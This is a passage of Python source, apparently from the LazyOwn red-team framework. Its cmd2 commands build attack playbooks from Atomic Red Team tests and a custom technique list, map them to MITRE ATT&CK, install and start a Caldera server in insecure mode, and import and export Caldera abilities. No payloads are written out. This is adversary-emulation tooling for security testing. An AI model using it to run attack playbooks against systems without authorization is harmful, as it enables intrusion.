        # Load Atomic Red Team tests
        yaml_files = glob.glob(os.path.join(atomic_yaml_path, "**", "*.yaml"), recursive=True)
        tests = {}
        for file in yaml_files:
            with open(file) as f:
                data = yaml.safe_load(f)
                if "atomic_tests" in data:
                    for test in data["atomic_tests"]:
                        tests[test["auto_generated_guid"]] = {
                            "name": test["name"],
                            "description": test.get("description", "No description available"),
                            "platforms": test.get("supported_platforms", []),
                            "command": test.get("executor", {}).get("command", "No command available"),
                            "prereq_command": test.get("dependencies", [{}])[0].get("prereq_command", ""),
                            "get_prereq_command": test.get("dependencies", [{}])[0].get("get_prereq_command", ""),
                            "cleanup_command": test.get("executor", {}).get("cleanup_command", ""),
                            "input_arguments": test.get("input_arguments", {}),
                            "mitre_id": data.get("attack_technique", "No MITRE ID available"),
                            "references": test.get("references", []),
                        }

        # Debug: Print the number of tests loaded
        print_msg(f"Loaded {len(tests)} Atomic Red Team tests.")

        # Filter tests based on command-line arguments
        filtered_tests = {}
        for test_id, test in tests.items():
            if all(
                filter_term.lower() in test["name"].lower() or filter_term.lower() in test["description"].lower()
                for filter_term in filters
            ):
                filtered_tests[test_id] = test

        # Debug: Print the number of filtered tests
        print_msg(f"Filtered {len(filtered_tests)} Atomic Red Team tests based on filters: {filters}")

        # Add filtered tests to the playbook with MITRE ATT&CK information
        for test_id, test in filtered_tests.items():
            mitre_technique = attack_store.query(
                [
                    Filter("type", "=", "attack-pattern"),
                    Filter("external_references.external_id", "=", test["mitre_id"]),
                ]
            )

            if mitre_technique:
                mitre_technique = mitre_technique[0]
                mitre_info = {
                    "mitre_id": test["mitre_id"],
                    "mitre_name": mitre_technique.get("name", "No name available"),
                    "mitre_description": mitre_technique.get("description", "No description available"),
                    "mitre_platforms": mitre_technique.get("x_mitre_platforms", []),
                    "mitre_data_sources": mitre_technique.get("x_mitre_data_sources", []),
                    "mitre_defensive_measures": mitre_technique.get("x_mitre_defensive_measures", []),
                    "mitre_examples": mitre_technique.get("x_mitre_examples", []),
                    "mitre_references": [ref.get("url") for ref in mitre_technique.get("external_references", [])],
                    "mitre_related_techniques": mitre_technique.get("x_mitre_related_techniques", []),
                    "mitre_mitigations": mitre_technique.get("x_mitre_mitigations", []),
                }
            else:
                mitre_info = {
                    "mitre_id": test["mitre_id"],
                    "mitre_name": "No name available",
                    "mitre_description": "No description available",
                    "mitre_platforms": [],
                    "mitre_data_sources": [],
                    "mitre_defensive_measures": [],
                    "mitre_examples": [],
                    "mitre_references": [],
                    "mitre_related_techniques": [],
                    "mitre_mitigations": [],
                }

            playbook["steps"].append(
                {
                    "atomic_id": test_id,
                    "name": test["name"],
                    "description": test["description"],
                    "platforms": test["platforms"],
                    "command": test["command"],
                    "prereq_command": test["prereq_command"],
                    "get_prereq_command": test["get_prereq_command"],
                    "cleanup_command": test["cleanup_command"],
                    "input_arguments": test["input_arguments"],
                    "references": test["references"],
                    "mitre_info": mitre_info,
                }
            )

        # Save the playbook to a YAML file
        playbook_file = os.path.join(playbook_dir, f"{playbook_name}.yaml")
        with open(playbook_file, "w") as f:
            yaml.dump(playbook, f, default_flow_style=False)

        print_msg(f"Playbook '{playbook_name}' generated successfully with {len(playbook['steps'])} steps.")

    @cmd2.with_category("10. Command & Control")
    def do_my_playbook(self, line):
        """
        Generates a playbook from your custom technique database.
        Usage: my_playbook <name> [filter]
        Example: my_playbook KerberosAttack password spray
        """

        from fnmatch import fnmatch

        playbook_dir = "playbooks"
        techniques_file = "my_techniques.json"

        if not os.path.exists(techniques_file):
            print_warn(f"Technique database not found: {techniques_file}")
            return

        with open(techniques_file) as f:
            techniques = json.load(f)

        args = line.strip().split()
        if not args:
            print_msg("Usage: my_playbook <name> [filter]")
            return

        playbook_name = args[0]
        filters = args[1:]

        # Crear estructura del playbook
        playbook = {
            "apt_name": playbook_name,
            "description": f"Custom playbook generated for {playbook_name}",
            "steps": [],
        }

        for tech in techniques:
            label = tech.get("label", "").lower()
            if all(fnmatch(label, f"*{term.lower()}*") for term in filters):
                step = {
                    "atomic_id": tech["id"],
                    "name": tech["label"],
                    "command": tech.get("command", ""),
                    "description": tech.get("description", "No description available"),
                    "prereq_command": tech.get("prereq_command", ""),
                    "cleanup_command": tech.get("cleanup_command", ""),
                }
                playbook["steps"].append(step)

        if not os.path.exists(playbook_dir):
            os.makedirs(playbook_dir)

        playbook_path = os.path.join(playbook_dir, f"{playbook_name}.yaml")
        with open(playbook_path, "w") as f:
            yaml.dump(playbook, f, default_flow_style=False)

        print_msg(f"Playbook '{playbook_name}' generated successfully with {len(playbook['steps'])} steps.")

    @cmd2.with_category("10. Command & Control")
    def do_caldera(self, line):
        """
        Installs and starts the Caldera server.

        This function:
            - Clones the Caldera repository recursively.
            - Installs the required dependencies.
            - Optionally installs GoLang (1.19+).
            - Starts the Caldera server with the provided parameters.

        Behavior:
            - Requires `git`, `python3`, and `pip3` to be installed.
            - Uses parameters from `self.params` for version/release.

        Usage:
            caldera
        """
        path = os.getcwd()
        caldera_repo = "https://github.com/mitre/caldera.git"
        caldera_path = os.path.join(path, "external", ".exploit", "caldera")

        try:
            if not os.path.exists(caldera_path):
                print_msg("Caldera is not installed. Installing...")
                self.cmd(f"git clone {caldera_repo} --recursive {caldera_path}")

            self.cmd(
                f"cd {caldera_path} && python3 -m venv env && source env/bin/activate && pip3 install -r requirements.txt"
            )

            golang_installed = self.cmd("go version") == 0
            if not golang_installed:
                print_msg("GoLang is not installed. Installing GoLang (1.19+)...")
                self.cmd("wget https://golang.org/dl/go1.19.linux-amd64.tar.gz")
                self.cmd("sudo tar -C /usr/local -xzf go1.19.linux-amd64.tar.gz")
                self.cmd("export PATH=$PATH:/usr/local/go/bin")

            print_msg("Starting the Caldera server...")
            command = f"mv {caldera_path}/conf/default.yml {caldera_path}/conf/default.yml.bak"
            print_msg(command)
            self.cmd(command)
            file_path = f"{caldera_path}/conf/default.yml"
            create_caldera_config(file_path)
            command = f"cd {caldera_path} && python3 server.py --insecure --build"
            print_msg(command)
            self.cmd(command)
            self.logcsv(f"caldera {command}")
        except Exception as e:
            print_error(f"Error: {e}")

    @cmd2.with_category("10. Command & Control")
    def do_caldera_import(self, line):
        """Import CALDERA abilities into LazyOwn playbooks.

        Usage:
            caldera_import <ability_id> [playbook_name]
            caldera_import all

        Examples:
            caldera_import 4e97e699-93d7-4046-b5b3-94968bf4ac1e
            caldera_import all
        """
        import os

        path = os.getcwd()
        caldera_path = os.path.join(path, "external", ".exploit", "caldera")
        abilities_dir = os.path.join(caldera_path, "data", "abilities")

        if not os.path.exists(abilities_dir):
            print_warn("CALDERA abilities not found. Clone CALDERA first: caldera")
            return

        playbook_dir = "playbooks"
        os.makedirs(playbook_dir, exist_ok=True)

        def _load_ability(ability_file: str) -> dict | None:
            try:
                with open(ability_file) as f:
                    return yaml.safe_load(f)
            except Exception:
                return None

        def _ability_to_step(ability: dict) -> dict:
            return {
                "atomic_id": ability.get("id", "unknown"),
                "name": ability.get("name", "Unnamed"),
                "description": ability.get("description", ""),
                "platforms": list(ability.get("platforms", {}).keys()),
                "command": "\n".join(e.get("command", "") for e in ability.get("executors", [])),
                "cleanup_command": "",
                "mitre_info": {
                    "mitre_id": ability.get("technique_id", "TXXXX"),
                    "mitre_name": ability.get("tactic", ""),
                },
            }

        if line.strip().lower() == "all":
            imported = 0
            playbook = {
                "apt_name": "CALDERA_Import",
                "description": "Imported CALDERA abilities",
                "steps": [],
            }
            for root, _, files in os.walk(abilities_dir):
                for fname in files:
                    if fname.endswith(".yml") or fname.endswith(".yaml"):
                        ability = _load_ability(os.path.join(root, fname))
                        if ability:
                            playbook["steps"].append(_ability_to_step(ability))
                            imported += 1
            out_file = os.path.join(playbook_dir, "caldera_import_all.yaml")
            with open(out_file, "w") as f:
                yaml.dump(playbook, f, default_flow_style=False)
            print_succ(f"Imported {imported} abilities to {out_file}")
        else:
            parts = line.strip().split()
            ability_id = parts[0]
            playbook_name = parts[1] if len(parts) > 1 else "caldera_import"
            found = False
            for root, _, files in os.walk(abilities_dir):
                for fname in files:
                    if fname.endswith(".yml") or fname.endswith(".yaml"):
                        ability = _load_ability(os.path.join(root, fname))
                        if ability and ability.get("id") == ability_id:
                            found = True
                            playbook = {
                                "apt_name": playbook_name,
                                "description": f"Imported from CALDERA ability {ability_id}",
                                "steps": [_ability_to_step(ability)],
                            }
                            out_file = os.path.join(playbook_dir, f"{playbook_name}.yaml")
                            with open(out_file, "w") as f:
                                yaml.dump(playbook, f, default_flow_style=False)
                            print_succ(f"Imported ability {ability_id} to {out_file}")
                            break
                if found:
                    break
            if not found:
                print_error(f"Ability {ability_id} not found in CALDERA.")

    @cmd2.with_category("10. Command & Control")
    def do_caldera_export(self, line):
        """Export a LazyOwn playbook to CALDERA ability YAML.

        Usage:
            caldera_export <playbook_name> [ability_id_prefix]

        Examples:
            caldera_export apt29
            caldera_export fin7 lazyown-
        """
        import os

        parts = line.strip().split()
        if not parts:
            print_error("Usage: caldera_export <playbook_name> [prefix]")
            return

        playbook_name = parts[0]
        prefix = parts[1] if len(parts) > 1 else "lazyown"
        playbook_path = os.path.join("playbooks", f"apt_{playbook_name}.yaml")

        if not os.path.exists(playbook_path):
            print_error(f"Playbook not found: {playbook_path}")
            return

        try:
            with open(playbook_path) as f:
                data = yaml.safe_load(f)
        except Exception as e:
            print_error(f"Failed to read playbook: {e}")
            return

        caldera_path = os.path.join("external", ".exploit", "caldera", "data", "abilities")
        os.makedirs(caldera_path, exist_ok=True)

        tactic_dir_map = {
            "initial_access": "initial-access",
            "execution": "execution",
            "persistence": "persistence",
            "privilege_escalation": "privilege-escalation",
            "defense_evasion": "defense-evasion",
            "credential_access": "credential-access",
            "lateral_movement": "lateral-movement",
            "collection": "collection",
            "exfiltration": "exfiltration",
            "impact": "impact",
        }

        exported = 0
        for idx, phase in enumerate(data.get("phases", []), 1):
            tactic = tactic_dir_map.get(phase.get("name", "").lower(), "unknown")
            tactic_dir = os.path.join(caldera_path, tactic)
            os.makedirs(tactic_dir, exist_ok=True)

            ability = {
                "id": f"{prefix}-{playbook_name}-{idx}",
                "name": f"{data['apt_name']} - {phase.get('technique_name', 'Step')} ({idx})",
                "description": phase.get("description", ""),
                "tactic": tactic,
                "technique_id": phase.get("technique_id", "TXXXX"),
                "technique_name": phase.get("technique_name", ""),
                "executors": [],
            }

            for test in phase.get("atomic_tests", []):
                ability["executors"].append(
                    {
                        "name": "sh" if "linux" in data.get("platforms", []) else "psh",
                        "command": f"# Atomic test {test.get('atomic_id', '')}\n# {test.get('name', '')}",
                        "cleanup": "",
                    }
                )

            out_file = os.path.join(tactic_dir, f"{ability['id']}.yml")
            with open(out_file, "w") as f:
                yaml.dump(ability, f, default_flow_style=False, sort_keys=False)
            exported += 1

        print_succ(f"Exported {exported} abilities to {caldera_path}")
